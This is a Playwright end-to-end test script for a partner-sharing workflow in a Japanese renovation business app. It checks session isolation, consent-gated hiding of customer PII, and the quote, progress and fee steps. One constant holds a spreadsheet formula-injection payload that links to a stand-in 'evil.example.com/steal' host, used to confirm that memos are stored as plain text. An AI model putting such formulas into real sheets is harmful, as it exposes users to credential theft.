// 共有データの検証（Playwright）：管理者（PC）・施工パートナーA（iPhone 13）・パートナーB（Pixel 7）が、別々のブラウザ（別のクッキー・別のストレージ）で、
// 同じサーバー上の「同じ案件データ」を見て、操作して、反映される様子を確かめる。サーバー側では本物の Apps Script をそのまま実行している。
// 使い方：node scripts/shared-e2e.mjs
import { chromium, devices } from 'playwright';
import assert from 'node:assert/strict';
import { mkdirSync, writeFileSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { startServer } from './shared-demo-server.mjs';
import { createWorld, PARTNER_SHEETS } from './lib/shared-store.mjs';

const SCRATCH = '/tmp/claude-0/-home-user-ehime-shuzen-desk/d82cd3f6-d042-5927-a55d-9cd834b7759e/scratchpad/phase4';
const SHOTS = join(SCRATCH, 'demo-shots/shared');
mkdirSync(SHOTS, { recursive: true });
const REPORT = join(SCRATCH, 'SHARED_VERIFICATION.md');

const ADMIN = 'admin@example.com', PARTNER_A_USER = 'partner-a@example.com', OTHER = 'other@example.com', STRANGER = 'stranger@example.com';
const PTN_A = 'PTN-20261201-001', PTN_B = 'PTN-20261201-002';
const jst = (n) => new Date(Date.now() + 9 * 3600e3 + n * 86400e3).toISOString().slice(0, 10);
const FORMULA = '=HYPERLINK("http://evil.example.com/steal","クリック")';
const PII = { name: '架空 次郎', tel: '05055550123', mail: 'jiro@kakuu-kanri.example.com', addr: '愛媛県松山市架空町4-5-6 架空ビル201', company: '架空管理株式会社' };
const PHOTO = 'https://drive.google.com/drive/folders/FAKEfolder0001ExampleOnly';
const DONE_PHOTO = 'https://drive.google.com/drive/folders/FAKEdoneFolder0001ExampleOnly';

const rows = [];
let seq = 0;
async function step(no, actor, action, expected, fn, opt = {}) {
  const id = `${no}`;
  try {
    const obs = await fn();
    rows.push({ id, actor, action, expected, observed: obs === undefined ? '期待どおり' : String(obs), pass: true });
  } catch (e) {
    rows.push({ pending: !!opt.pending, id, actor, action, expected, observed: 'NG: ' + String(e.message).split('\n').slice(0, 3).join(' ／ ').slice(0, 400), pass: false, finding: !!opt.finding, pending: !!opt.pending });
  }
  const r = rows[rows.length - 1];
  console.log((r.pass ? 'PASS ' : r.finding ? 'FIND ' : 'FAIL ') + id + ' ' + action + (r.pass ? '' : '\n      ' + r.observed));
}

const server = await startServer({ port: 0 });
const BASE = server.url, W = server.world;
const browser = await chromium.launch();
const ctxOpts = {
  admin: { viewport: { width: 1366, height: 900 }, deviceScaleFactor: 2 },
  partnerA: { ...devices['iPhone 13'] },
  other: { ...devices['Pixel 7'] },
  stranger: { ...devices['Pixel 7'] },
};
const ctx = {}, page = {};
for (const k of Object.keys(ctxOpts)) { ctx[k] = await browser.newContext({ ...ctxOpts[k], locale: 'ja-JP', timezoneId: 'Asia/Tokyo' }); page[k] = await ctx[k].newPage(); }
const consoleErrors = [];
for (const k of Object.keys(page)) page[k].on('pageerror', (e) => consoleErrors.push(k + ': ' + e.message));

async function login(who, email) {
  const p = page[who];
  await p.goto(BASE + '/login');
  await p.locator(`button[data-user="${email}"]`).click();
  await p.waitForURL(BASE + '/');
}
const shot = async (who, name) => { await page[who].screenshot({ path: join(SHOTS, `${String(++seq).padStart(2, '0')}_${who}_${name}.png`), fullPage: true }); };
const settle = (p) => p.waitForFunction(() => { const m = document.querySelector('main'); return m && !/読み込み中/.test(m.textContent); }, null, { timeout: 8000 });
async function adminGo(screen) { await page.admin.evaluate((s) => { location.hash = '#' + s; location.reload(); }, screen); await page.admin.waitForLoadState('load'); await settle(page.admin); }
async function adminOpen(screen) { await page.admin.goto(BASE + '/admin'); await settle(page.admin); if (screen && screen !== 'home') await adminGo(screen); }
const toastHas = async (p, re) => { const t = p.locator('.toast, #toast').filter({ hasText: re }).filter({ visible: true }).first(); await t.waitFor({ timeout: 8000 }); return (await t.textContent()).trim(); };
const toastText = async (p) => { const t = p.locator('.toast, #toast').filter({ visible: true }).first(); await t.waitFor({ timeout: 6000 }); return (await t.textContent()).trim(); };
const rpc = (p, path, fn, args = []) => p.evaluate(async ([path, fn, args]) => (await fetch(path, { method: 'POST', credentials: 'same-origin', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ fn, args }) })).json(), [path, fn, args]);
const bodyText = (p) => p.locator('body').innerText();
const masterRow = (no) => { const b = W.A.mock.book('sheet1'); const h = b.hdr['案件']; const r = b.rows['案件'].find((x) => String(x[h.indexOf('案件番号')]) === no); return r ? Object.fromEntries(h.map((k, i) => [k, r[i]])) : null; };
const setMaster = (no, patch) => { const b = W.A.mock.book('sheet1'); const h = b.hdr['案件']; const r = b.rows['案件'].find((x) => String(x[h.indexOf('案件番号')]) === no); Object.entries(patch).forEach(([k, v]) => { r[h.indexOf(k)] = v; }); };
const partnerAnswers = (d, no) => W.sheetRows(PARTNER_SHEETS[d], '回答').filter((r) => !no || r['案件番号'] === no);
const partnerCases = (d) => W.sheetRows(PARTNER_SHEETS[d], '担当案件');

// ============================ 準備：ログイン（別々のブラウザ） ============================
await login('admin', ADMIN); await login('partnerA', PARTNER_A_USER); await login('other', OTHER); await login('stranger', STRANGER);

await step('0-1', '管理者(PC)／パートナーA(iPhone)／B(Pixel)', '別々のブラウザコンテキスト（別クッキー）で、別々の利用者としてログイン', '3者のセッションが別々で、HttpOnly（画面のJSから読めない）', async () => {
  const c = {}; for (const k of ['admin', 'partnerA', 'other']) c[k] = (await ctx[k].cookies()).find((x) => x.name === 'sid');
  assert.ok(c.admin && c.partnerA && c.other, 'sid が無い');
  assert.equal(new Set([c.admin.value, c.partnerA.value, c.other.value]).size, 3, 'セッションが同一');
  assert.ok(c.admin.httpOnly && c.partnerA.httpOnly && c.other.httpOnly, 'HttpOnly でない');
  for (const k of ['admin', 'partnerA', 'other']) assert.equal(await page[k].evaluate(() => document.cookie), '', k + ' のJSからクッキーが読める');
  assert.equal(new Set([...server.sessions.values()]).size, 4);
  return '4つの別セッション（admin / partnerA / other / stranger）。sid は HttpOnly、document.cookie は空';
});

// ============================ 手順1：管理者が案件を作り、パートナーAに割り当てる ============================
let caseNo = '', replyId = '', toastMsg = '';
await step('1-1', '管理者(PC)', '「返信」画面で、架空の返信（商談希望・架空管理株式会社）から「案件にする」', '案件番号 MAS-… が作られる', async () => {
  await adminOpen('replies');
  const card = page.admin.locator('.card', { hasText: PII.company }).first();
  await card.waitFor();
  await shot('admin', 'replies');
  await card.getByRole('button', { name: '案件にする' }).click();
  toastMsg = await toastText(page.admin);
  const m = /(MAS-\S+|MAT-\S+)\s/.exec(toastMsg); assert.ok(m, 'toast: ' + toastMsg);
  caseNo = m[1];
  const rep = await rpc(page.admin, '/rpc/admin', 'adminReplies');
  replyId = rep.result.items.find((x) => x.companyId === 'C-0001').id;
  return toastMsg + '（返信 ' + replyId + '）';
});
assert.ok(caseNo, '案件が作れなかったので続行できません');

await step('1-2', '管理者', '管理者が、案件の台帳行に顧客情報と写真フォルダを記入（架空）。実際の運用で人がシートに書く内容', '台帳に氏名・電話・メール・番地付き住所・写真フォルダが入る（パートナーへ渡す前の状態）', async () => {
  setMaster(caseNo, { ご担当者名: PII.name, 電話番号: "'" + PII.tel, メールアドレス: PII.mail, 物件住所: PII.addr, 物件エリア: '松山市', '物件・建物種別': '店舗ビル', 補足説明: `${PII.name}（${PII.tel}／${PII.mail}）が窓口。なるべく早く`, 緊急度: '1か月以内', 写真フォルダ: PHOTO, 相談内容: `外壁のひび割れと雨漏りの相談。連絡は${PII.tel}まで` });
  const m = masterRow(caseNo); assert.equal(m['ご担当者名'], PII.name);
  return '台帳（管理者側の案件）：' + caseNo + ' 顧客同意=' + (m['顧客同意(共有)'] || '未');
});

await step('1-3', '管理者(PC)', '「案件」画面で、この案件を「施工パートナーに割り当てる」→ パートナーA（施工パートナーA）、回答期限、現地調査=必要', '「割り当てました」。同意前なので写真フォルダは共有されない旨が表示される', async () => {
  await adminGo('cases');
  const card = page.admin.locator('.card', { hasText: caseNo }).first();
  await card.getByRole('button', { name: '施工パートナーに割り当てる' }).click();
  const sh = page.admin.locator('.sheet');
  await sh.waitFor();
  const note = await sh.innerText(); assert.match(note, /同意がまだのため、写真フォルダのリンクは書かれません/);
  await sh.getByLabel('協力会社').selectOption(PTN_A);
  await sh.locator('input[type=date]').fill(jst(7));
  await sh.getByPlaceholder('管理者メモ').fill('外壁の状況確認をお願いします（架空）');
  await shot('admin', 'assign-sheet');
  await sh.getByRole('button', { name: '割り当てる', exact: true }).click();
  const t = await toastText(page.admin); assert.match(t, /割り当てました/);
  const rowsA = partnerCases('a'); assert.equal(rowsA.length, 1);
  assert.equal(rowsA[0]['担当者メール'], PARTNER_A_USER);
  return t + '（パートナーAのシートに1行。担当者メール=' + PARTNER_A_USER + '）';
});

// ============================ 手順2：施工パートナーA（スマホ）が見る：同意前は限定情報だけ ============================
let partnerAStatus = '';
await step('2-1', 'パートナーA(iPhone)', 'スマホで /partner を開く（別ブラウザ・別クッキー）。一覧に管理者が作った案件が出る', '一覧に案件番号・エリア・工種・「回答待ち」・次にやること', async () => {
  await page.partnerA.goto(BASE + '/partner');
  await page.partnerA.locator('.card.tap', { hasText: caseNo }).waitFor();
  const t = await bodyText(page.partnerA);
  assert.match(t, /回答待ち/); assert.match(t, /松山市/);
  await shot('partnerA', 'list');
  return '案件 ' + caseNo + '（松山市／回答待ち）が表示';
});
await step('2-2', 'パートナーA(iPhone)', '案件を開く。同意前に見える情報を、実際の規則（README／PartnerApp）で確認', 'エリア（市町＋町名）・工種・建物・伏字済み内容・写真リンクなし。氏名・電話・メール・番地以下・会社名は出ない', async () => {
  await page.partnerA.locator('.card.tap', { hasText: caseNo }).click();
  await page.partnerA.getByText('次にやること').first().waitFor();
  const t = await bodyText(page.partnerA);
  for (const bad of [PII.name, '次郎', PII.tel, '0505555', PII.mail, 'kakuu-kanri', PII.addr, '4-5-6', PII.company]) assert.ok(!t.includes(bad), '漏えい: ' + bad);
  assert.ok(!(await page.partnerA.locator('a', { hasText: '写真を開く' }).count()), '同意前なのに写真リンクが出ている');
  assert.match(t, /松山市/); assert.match(t, /外壁|ひび割れ/);
  assert.match(t, /お名前・電話番号・メールは、この画面には出ません/);
  await shot('partnerA', 'case-before-consent');
  const api = await rpc(page.partnerA, '/rpc/partner/a', 'getMyCase', [caseNo]); assert.equal(api.ok, true);
  const j = JSON.stringify(api.result);
  for (const bad of [PII.name, PII.tel, PII.mail, '4-5-6', PII.company]) assert.ok(!j.includes(bad), 'APIに漏えい: ' + bad);
  assert.equal(api.result.photoFolderUrl, '');
  return `表示: エリア=${api.result.area}／工種=${api.result.workType}／建物=${api.result.buildingType}／内容="${api.result.repairText}"／写真リンク=なし。氏名・電話・メール・番地・会社名は画面にも戻り値にも無い`;
});
await step('2-3', 'パートナーA(iPhone)', 'ストレージを確認：共有 localStorage が無いこと', '施工パートナーA側の localStorage/sessionStorage に案件データが無い（空）。管理側とも別', async () => {
  const z = await page.partnerA.evaluate(() => ({ ls: Object.keys(localStorage), ss: Object.keys(sessionStorage), dump: JSON.stringify(localStorage) + JSON.stringify(sessionStorage) }));
  const a = await page.admin.evaluate(() => ({ ls: Object.keys(localStorage), dump: JSON.stringify(localStorage) }));
  assert.deepEqual(z.ls, []); assert.deepEqual(z.ss, []); assert.ok(!z.dump.includes(caseNo));
  assert.ok(!a.dump.includes(caseNo), '管理側の localStorage に案件データ');
  assert.notEqual(page.partnerA.context(), page.admin.context());
  return `施工パートナーA localStorage=[] sessionStorage=[]、管理者 localStorage=[${a.ls.join(',')}]（案件番号を含まない）。データはサーバーの共有スプレッドシートにだけある`;
});

// ============================ 手順3：施工パートナーAが施工可否＝可 ============================
await step('3-1', 'パートナーA(iPhone)', '「回答する」→「対応できます」＋理由 →「回答する」', '「送りました」。状態が「現地確認日待ち」へ。履歴に 対応可否：対応可＋理由', async () => {
  await page.partnerA.getByRole('button', { name: '回答する', exact: true }).first().click();
  await page.partnerA.getByRole('button', { name: '対応できます', exact: true }).click();
  await page.partnerA.locator('textarea').fill('来週から着手できます。足場の手配も可能です（架空）');
  await shot('partnerA', 'answer-form');
  await page.partnerA.getByRole('button', { name: '回答する', exact: true }).last().click();
  const t = await toastText(page.partnerA); assert.match(t, /送りました/);
  await page.partnerA.getByText('対応可否：対応可').waitFor();
  partnerAStatus = await bodyText(page.partnerA);
  assert.match(partnerAStatus, /現地確認日待ち/);
  await shot('partnerA', 'answered');
  return '履歴「対応可否：対応可」＋理由。状態=現地確認日待ち';
});

// ============================ 手順4：管理者が取り込みで確認（別ブラウザ） ============================
await step('4-1', '管理者(PC)', '別ブラウザの管理画面で「施工パートナー連携」を開き直す（取り込み前）', '割り当て済みの案件に、施工パートナーAの回答（対応可）と「未取込 1件」が見える', async () => {
  await adminOpen('partner');
  await page.admin.locator('.card', { hasText: caseNo }).first().waitFor();
  const t = await bodyText(page.admin);
  assert.match(t, new RegExp(caseNo)); assert.match(t, /回答：対応可/); assert.match(t, /未取込 1件/);
  await shot('admin', 'partner-before-pull');
  return '回答：対応可（理由つき）／未取込 1件が、スマホ側の入力を反映して表示された';
});
await step('4-2', '管理者(PC)', '「パートナーの回答を取り込む」（画面のボタン＝adminPullPartner）', '「1件を取り込みました」。台帳の案件の段階が「施工側確認」、対応可否回答の日時が入る', async () => {
  await page.admin.getByRole('button', { name: /パートナーの回答を取り込む/ }).click();
  const t = await toastText(page.admin); assert.match(t, /1件を取り込みました/);
  const m = masterRow(caseNo);
  assert.ok(String(m['対応可否回答（feasibility_at）']).length > 5); assert.equal(m['営業段階'], '施工側確認');
  assert.match(String(m['メモ']), /パートナー回答（対応可否）：対応可／来週から/);
  await page.admin.reload(); await settle(page.admin);
  await shot('admin', 'partner-after-pull');
  return t + '／台帳：営業段階=' + m['営業段階'] + '、対応可否回答日時=' + m['対応可否回答（feasibility_at）'];
});

// ============================ 手順5・6：顧客の同意 → パートナーへ共有 ============================
let hand0;
await step('5-1', '管理者(PC)', '同意の前に、引き継ぎカード（LINEで施工側に渡す文）を確認', '同意前は企業名・担当者名・電話・メールが載らない（匿名）', async () => {
  hand0 = await rpc(page.admin, '/rpc/admin', 'adminHandoff', [replyId]);
  assert.equal(hand0.ok, true); assert.equal(hand0.result.consent, false);
  assert.match(hand0.result.text, /未取得（担当者名・電話・メールは載せていません）/);
  assert.ok(!hand0.result.text.includes(PII.company));
  return '同意状況=未取得。企業名は「' + /企業名：([^\n]*)/.exec(hand0.result.text)[1] + '」';
});
await step('5-2', '管理者(PC)', '「返信」画面で「顧客が、施工側への情報共有に同意した」をチェック（記録）', '「同意を記録しました」。台帳の案件・返信の両方に同意が入る', async () => {
  await adminGo('replies');
  await page.admin.locator('#cs' + replyId).check();
  const t = await toastText(page.admin); assert.match(t, /同意を記録しました/);
  assert.equal(String(masterRow(caseNo)['顧客同意(共有)']).toUpperCase(), 'TRUE');
  await page.admin.reload(); await settle(page.admin); await adminGo('replies');
  assert.ok(await page.admin.locator('#cs' + replyId).isChecked());
  await shot('admin', 'consent-recorded');
  return t + '（台帳 顧客同意(共有)=TRUE。再読み込みしても保持）';
});
await step('5-3', 'パートナーA(iPhone)', '同意を記録した直後の、施工パートナーAの画面（再割り当て前）を確認', '同意前の限定情報のまま、または同意が反映されて写真リンクのみ追加。氏名・電話・メールは出ない', async () => {
  await page.partnerA.reload(); await page.partnerA.locator('.card.tap', { hasText: caseNo }).click(); await page.partnerA.getByText('次にやること').first().waitFor();
  const n = await page.partnerA.locator('a', { hasText: '写真を開く' }).count(); const t = await bodyText(page.partnerA);
  for (const bad of [PII.name, PII.tel, PII.mail, PII.company]) assert.ok(!t.includes(bad), '漏えい: ' + bad);
  return n ? '同意の記録がパートナー側に反映済み（写真リンクが出た）。連絡先は出ない' : '同意の記録だけではパートナー側は変わらない（写真リンクなし）。再割り当てで反映される';
});
await step('5-4', '管理者(PC)', '【画面の確認】同意後に、割り当て済みの案件を「再割り当て」する画面の操作があるか', '再割り当て（写真フォルダの共有）の操作が管理画面にある', async () => {
  await adminGo('cases');
  const card = page.admin.locator('.card', { hasText: caseNo }).first();
  const n = await card.getByRole('button', { name: /割り当てる/ }).count();
  assert.ok(n > 0, '割り当て済みの案件には「割り当てる」ボタンが出ない（adminAssign を呼ぶ手段が画面に無い）。同意後に写真フォルダをパートナーへ共有するには再割り当てが必要');
}, { finding: true, pending: true });
await step('5-5', '管理者', '管理者が adminAssign を再実行（画面のボタンと同じ関数。画面に再割り当てが無いため google.script.run で直接）', '「割り当てを更新しました」。写真フォルダURLがパートナーAのシートに入る（同意あり）', async () => {
  const r = await rpc(page.admin, '/rpc/admin', 'adminAssign', [caseNo, PTN_A, jst(7).replace(/-/g, '/'), '要', '同意を得ました（架空）']);
  assert.equal(r.ok, true, JSON.stringify(r)); assert.equal(r.result.ok, true, JSON.stringify(r.result)); assert.equal(r.result.reassigned, true); assert.equal(r.result.photoShared, true);
  const pc = partnerCases('a'); assert.equal(pc.length, 1, '行が重複');
  assert.equal(pc[0]['写真フォルダURL'], PHOTO);
  assert.equal(partnerAnswers('a', caseNo).length, 1, '回答が消えた');
  return '再割り当て成功。行は1行のまま、写真フォルダURLを更新。施工パートナーAの回答履歴は保持';
});
await step('6-1', 'パートナーA(iPhone)', '再読み込みして、同意後に見えるものを確認', '写真リンク「写真を開く」が出る。氏名・電話・メール・番地は引き続き出ない（連絡先はアプリでは渡さない設計）', async () => {
  await page.partnerA.reload(); await page.partnerA.locator('.card.tap', { hasText: caseNo }).click(); await page.partnerA.getByText('次にやること').first().waitFor();
  const a = page.partnerA.locator('a', { hasText: '写真を開く' }); assert.equal(await a.count(), 1);
  assert.equal(await a.getAttribute('href'), PHOTO);
  const t = await bodyText(page.partnerA);
  for (const bad of [PII.name, PII.tel, PII.mail, '4-5-6', PII.company]) assert.ok(!t.includes(bad), '漏えい: ' + bad);
  await shot('partnerA', 'case-after-consent');
  return '写真を開く→' + PHOTO + '。連絡先（氏名・電話・メール）はパートナーのアプリには出ない（README「見られないもの」のとおり）';
});
await step('6-2', '管理者(PC)', '同意後の引き継ぎカード（LINEで施工側に渡す文）に、連絡先が載る', '同意取得済みになり、企業名・連絡先が載る（管理者が人の手で渡す）', async () => {
  await adminGo('replies');
  await page.admin.locator('.card', { hasText: PII.company }).first().getByRole('button', { name: '施工側に引き継ぐ' }).click();
  await page.admin.locator('.sheet').waitFor();
  const t = await page.admin.locator('.sheet').evaluate((e) => e.innerText + '\n' + [...e.querySelectorAll('textarea,input')].map((x) => x.value).join('\n'));
  assert.match(t, /同意あり/); assert.ok(!/同意なし/.test(t));
  await shot('admin', 'handoff-card-after-consent');
  await page.admin.keyboard.press('Escape'); await page.admin.locator('.sheet-bg').click({ position: { x: 5, y: 5 } }).catch(() => {});
  const r = await rpc(page.admin, '/rpc/admin', 'adminHandoff', [replyId]);
  assert.equal(r.result.consent, true); assert.match(r.result.text, /同意状況：取得済/); assert.match(r.result.text, new RegExp('企業名：' + PII.company)); assert.match(r.result.text, /連絡先：/);
  assert.ok(!r.result.line.includes(PII.company) && !/連絡先：/.test(r.result.line), 'LINE短縮版に連絡先');
  return '画面は「同意あり」。完全版のカード（adminHandoff の text）に企業名と連絡先が載る（管理者が人の手で渡す）。LINE短縮版（画面に表示）には連絡先を含まない';
});

// ============================ 手順7：施工パートナーAが現地確認日・見積・日程・進捗 ============================
const PFX = async (btn) => page.partnerA.getByRole('button', { name: btn, exact: true }).first().click();
const toCase = async () => { await page.partnerA.goto(BASE + '/partner'); await page.partnerA.locator('.card.tap', { hasText: caseNo }).click(); await page.partnerA.getByText('次にやること').first().waitFor(); };
await step('7-1', 'パートナーA(iPhone)', '「現地確認日を登録」（3日後）', '履歴に 現地確認日。状態「見積待ち」', async () => {
  await toCase(); await PFX('現地確認日を登録');
  await page.partnerA.locator('input[type=date]').fill(jst(3)); await page.partnerA.locator('textarea').fill('午前中に伺います');
  await page.partnerA.getByRole('button', { name: '登録する', exact: true }).click(); await toastText(page.partnerA);
  await page.partnerA.getByText('現地確認日：' + jst(3)).waitFor(); assert.match(await bodyText(page.partnerA), /見積待ち/);
  return '現地確認日 ' + jst(3) + '／状態=見積待ち';
});
await step('7-2', 'パートナーA(iPhone)', '「見積金額を入力」480000円', '履歴に 見積 480,000円。状態「日程待ち」', async () => {
  await PFX('見積金額を入力');
  await page.partnerA.locator('input[type=text]').fill('480000'); await page.partnerA.locator('textarea').fill('足場込み・税抜（架空）');
  await page.partnerA.getByRole('button', { name: '見積を送る', exact: true }).click(); await toastText(page.partnerA);
  await page.partnerA.getByText(/見積：480000（480,000円）/).waitFor(); assert.match(await bodyText(page.partnerA), /日程待ち/);
  await shot('partnerA', 'quote-sent');
  return '見積 480,000円／状態=日程待ち';
});
await step('8-1', '管理者(PC)', '別ブラウザで「パートナーの回答を取り込む」→ 現地確認日と見積が反映される', '取り込み2件。台帳：段階=見積提出、見積金額=480000、現調日確定が入る。画面に 現調日・見積 ¥480,000', async () => {
  await adminOpen('partner');
  assert.match(await bodyText(page.admin), /未取込 2件/);
  await page.admin.getByRole('button', { name: /パートナーの回答を取り込む/ }).click();
  const t = await toastText(page.admin); assert.match(t, /2件を取り込みました/);
  const m = masterRow(caseNo);
  assert.equal(m['見積金額'], ''); assert.equal(m['営業段階'], '現地調査');      // パートナーの金額は台帳の見積を直接変えない（提示額として記録するだけ）
  assert.ok(String(m['現調日確定（site_visit_scheduled_at）']).includes(jst(3).replace(/-/g, '/')) || String(m['現調日確定（site_visit_scheduled_at）']).length > 3);
  await page.admin.reload(); await settle(page.admin);
  const u = await bodyText(page.admin); assert.match(u, new RegExp('現調日：' + jst(3).replace(/-/g, '/'))); assert.match(u, /パートナー提示額（候補）：¥480,000/);
  await shot('admin', 'partner-quote-visit');
  await page.admin.locator('.card', { hasText: caseNo }).first().getByRole('button', { name: /この金額を見積にする/ }).click();      // 管理者が確認して採用する
  { const sh0 = page.admin.locator('.sheet'); await sh0.getByRole('button', { name: '記録する' }).click(); assert.match(await toastText(page.admin), /見積を記録しました/); }
  assert.equal(Number(masterRow(caseNo)['見積金額']), 480000); assert.equal(masterRow(caseNo)['営業段階'], '見積提出');
  return t + '／台帳：営業段階=' + m['営業段階'] + '、見積金額=' + m['見積金額'] + '／画面に 現調日・見積 ¥480,000';
});
await step('7-3', 'パートナーA(iPhone)', '「施工日程を登録」（14日後〜16日後）', '履歴に 施工日程。状態「施工中」', async () => {
  await toCase(); await PFX('施工日程を登録');
  const d = page.partnerA.locator('input[type=date]'); await d.nth(0).fill(jst(14)); await d.nth(1).fill(jst(16));
  await page.partnerA.getByRole('button', { name: '登録する', exact: true }).click(); await toastText(page.partnerA);
  await page.partnerA.getByText(`施工日程：${jst(14)}〜${jst(16)}`).waitFor(); assert.match(await bodyText(page.partnerA), /施工中/);
  return `施工日程 ${jst(14)}〜${jst(16)}／状態=施工中`;
});
await step('7-4', 'パートナーA(iPhone)', '「進み具合を更新」＝着工。一言メモに数式（=HYPERLINK…）を入力（数式注入の確認）', '履歴に 進捗：着工。メモは文字としてそのまま表示される', async () => {
  await PFX('進み具合を更新');
  await page.partnerA.getByRole('button', { name: '着工', exact: true }).click(); await page.partnerA.locator('textarea').fill(FORMULA);
  await page.partnerA.getByRole('button', { name: '更新する', exact: true }).click(); await toastText(page.partnerA);
  await page.partnerA.getByText('進捗：着工').waitFor();
  assert.ok((await bodyText(page.partnerA)).includes(FORMULA), 'メモが文字として表示されていない');
  await shot('partnerA', 'progress');
  return '進捗：着工。メモ=「' + FORMULA + '」が文字として表示（リンクにならない）';
});
await step('7-5', 'サーバー(共有シート)', '数式注入の確認：パートナーのシートに保存された値を直接見る', 'メモは文字列（先頭は = のまま、数式ではない）。モックの数式検出に引っかからない', async () => {
  const a = partnerAnswers('a', caseNo).find((r) => r['種別'] === '進捗');
  assert.equal(typeof a['メモ'], 'string', '数式オブジェクトとして保存された: ' + JSON.stringify(a['メモ']));
  assert.equal(a['メモ'], FORMULA);
  const f = W.deployments.a.mock.state.formulas.concat(W.A.mock.state.formulas);
  assert.ok(!f.some((x) => /HYPERLINK/.test(String(x))), '数式として保存: ' + f.join('|'));
  return 'パートナーシートの メモ セル＝文字列「' + a['メモ'].slice(0, 30) + '…」（typeof string）。数式として書かれた記録なし';
});
await step('8-2', '管理者(PC)', '別ブラウザで取り込み → 施工日程と進捗が反映。台帳側でも数式にならない', '取り込み2件。台帳：着工日、メモにパートナー回答。台帳のメモは文字列', async () => {
  await adminOpen('partner');
  await page.admin.getByRole('button', { name: /パートナーの回答を取り込む/ }).click();
  const t = await toastText(page.admin); assert.match(t, /2件を取り込みました/);
  await page.admin.reload(); await settle(page.admin);
  const u = await bodyText(page.admin); assert.match(u, new RegExp('工程：' + jst(14).replace(/-/g, '-'))); assert.match(u, /進捗：着工/);
  const m = masterRow(caseNo); assert.equal(typeof m['メモ'], 'string'); assert.match(m['メモ'], /パートナー回答（進捗）：着工／/);
  assert.ok(!W.A.mock.state.formulas.some((x) => /HYPERLINK/.test(String(x))), '台帳に数式が書かれた');
  await shot('admin', 'partner-schedule-progress');
  return t + '／画面に 工程・進捗：着工。台帳メモは文字列で、数式の書き込みなし';
});

// ============================ 手順9：施工パートナーAが完了報告 ============================
await step('9-1', 'パートナーA(iPhone)', '「完了を報告」：完了写真のリンク（ドライブ）＋メモ', '「完了報告済み」。履歴に 完了', async () => {
  await toCase(); await PFX('完了を報告');
  await page.partnerA.locator('input[type=url]').fill(DONE_PHOTO); await page.partnerA.locator('textarea').fill('外壁補修が完了しました。引き渡し済み（架空）');
  await page.partnerA.getByRole('button', { name: '完了を報告する', exact: true }).click(); await toastText(page.partnerA);
  await page.partnerA.getByText('完了：完了').waitFor(); assert.match(await bodyText(page.partnerA), /完了報告済み/);
  await shot('partnerA', 'completed');
  return '状態=完了報告済み。履歴に「完了：完了」';
});
await step('9-2', 'パートナーA(iPhone)', '完了報告のあとに、状態を変える操作を試す（進捗更新・見積）', '拒否される（「完了を報告済みのため、操作できません」）。管理者への連絡（報告）だけは可', async () => {
  const r1 = await rpc(page.partnerA, '/rpc/partner/a', 'updateProgress', [caseNo, '工事中', '']);
  const r2 = await rpc(page.partnerA, '/rpc/partner/a', 'submitQuote', [caseNo, 999999, '']);
  assert.equal(r1.ok, false); assert.match(r1.error, /完了を報告済み/); assert.equal(r2.ok, false); assert.match(r2.error, /完了を報告済み/);
  const r3 = await rpc(page.partnerA, '/rpc/partner/a', 'sendReport', [caseNo, '引き渡し後の質問です（架空）', '質問']); assert.equal(r3.ok, true);
  return '進捗更新・見積は拒否。sendReport のみ受理';
});

// ============================ 手順10：管理者が 成約・報酬・完了 ============================
await step('10-1', '管理者(PC)', '別ブラウザで取り込み → 完了報告と連絡が反映', '取り込み2件（完了・報告）。画面に「完了報告（写真あり）」「報告：質問」', async () => {
  await adminOpen('partner');
  await page.admin.getByRole('button', { name: /パートナーの回答を取り込む/ }).click();
  const t = await toastText(page.admin); assert.match(t, /2件を取り込みました/);
  await page.admin.reload(); await settle(page.admin);
  const u = await bodyText(page.admin); assert.match(u, /完了報告（写真あり）/); assert.match(u, /報告：質問／引き渡し後の質問/);
  const m = masterRow(caseNo); assert.equal(String(m['完了（completed_at）'] || ''), '');     // パートナーの完了報告では、台帳の完了日は入らない（管理者が「施工完了」を押す）
  return t + '／台帳 完了（completed_at）は空のまま。段階は管理者が決めるため「' + m['営業段階'] + '」のまま';
});
await step('10-2', '管理者(PC)', '「案件」画面で「成約にする」（成約金額480000・税抜）', '「成約にしました」。段階=成約', async () => {
  await adminGo('cases');
  await page.admin.locator('.card', { hasText: caseNo }).first().getByRole('button', { name: '成約にする' }).click();
  const sh = page.admin.locator('.sheet'); await sh.locator('input[type=number]').fill('480000');
  await sh.getByRole('button', { name: '記録する' }).click();
  const t = await toastText(page.admin); assert.match(t, /成約にしました/);
  const m = masterRow(caseNo); assert.equal(m['営業段階'], '成約'); assert.equal(Number(m['成約金額']), 480000);
  return t + '／台帳：営業段階=成約、成約金額=480000';
});
await step('10-3', '管理者(PC)', '「施工完了にする」', '「施工完了にしました」。段階=施工完了', async () => {
  await page.admin.locator('.card', { hasText: caseNo }).first().getByRole('button', { name: '施工完了にする' }).click();
  await page.admin.locator('.sheet').getByRole('button', { name: '施工完了にする' }).click();
  const t = await toastHas(page.admin, /施工完了にしました/);
  await page.admin.reload(); await settle(page.admin); await adminGo('cases');
  const c = page.admin.locator('.card', { hasText: caseNo }).first(); assert.match(await c.innerText(), /施工完了/);
  await shot('admin', 'case-completed');
  return t + '／案件カードの段階=施工完了';
});
await step('10-4', '管理者(PC)', '「売上・報酬」で「報酬を作る」（報酬率は設定値）', '報酬台帳に1件。報酬額＝成約金額480,000円×設定の報酬率（FEE_RATE）。状態=未請求', async () => {
  await adminGo('fees');
  await page.admin.locator('.card', { hasText: caseNo }).first().getByRole('button', { name: '報酬を作る' }).click();
  const t = await toastText(page.admin); assert.match(t, /報酬を作り/);
  await page.admin.reload(); await settle(page.admin); await adminGo('fees');
  const f = (await rpc(page.admin, '/rpc/admin', 'adminFees')).result.items.filter((x) => x.caseNo === caseNo);
  assert.equal(f.length, 1); assert.equal(f[0].amount, 480000); assert.equal(f[0].fee, Math.floor(480000 * Number(W.A.props.FEE_RATE)), '報酬額が 成約金額×設定率 と違う'); assert.equal(f[0].state, '未請求');
  const led = W.sheetRows('sheet1', '報酬台帳').filter((r) => String(r['案件ID']) === caseNo); assert.equal(led.length, 1);
  await shot('admin', 'fee-ledger');
  return `報酬台帳 ${f[0].id}：成約 ${f[0].amount}円／報酬 ${f[0].fee}円＋税 ${f[0].tax}円＝${f[0].total}円／${f[0].state}`;
});
